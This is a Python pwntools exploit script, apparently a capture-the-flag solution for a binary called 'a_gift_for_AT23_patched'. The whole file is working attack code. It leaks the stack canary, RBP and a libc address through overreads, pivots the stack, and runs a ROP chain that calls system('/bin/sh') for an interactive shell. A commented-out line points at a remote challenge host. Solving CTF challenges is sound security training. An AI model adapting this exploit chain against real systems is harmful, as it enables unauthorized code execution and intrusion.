from pwn import *

libc = ELF('./libc.so.6')

p = process('./a_gift_for_AT23_patched')
# p = remote('62.171.183.36', 30011)

payload = b'A' * 25
p.sendafter(b'> ', payload)

p.recvuntil(b'A' * 25)
canary = u64(b'\x00' + p.recv(7))
log.success(f'Canary : {hex(canary)}')

rbp = u64(p.recv(6) + b'\x00\x00')
log.success(f'RBP : {hex(rbp)}')

fake_rbp = rbp + 0x10
payload = b'\x00' * 0x18
payload += p64(canary)
payload += p64(rbp)
payload += b'\xa2'
p.sendafter(b'> ', payload)

p.sendafter(b'> ', b'A' * 0x40)

p.recvuntil(b'A' * 0x40)
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x2a641
log.success(f'Libc Base : {hex(libc.address)}')

pop_rdi = libc.address + 0x3d61d
ret = libc.address + 0x289fe 
binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.symbols['system']
leave_ret = libc.address + 0x29bc9

payload = p64(ret)
payload += p64(system)
payload += p64(0xdeadbeef)
payload += p64(canary)
payload += p64(rbp-0x40)
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(leave_ret)


p.sendafter(b'> ', payload)

p.interactive()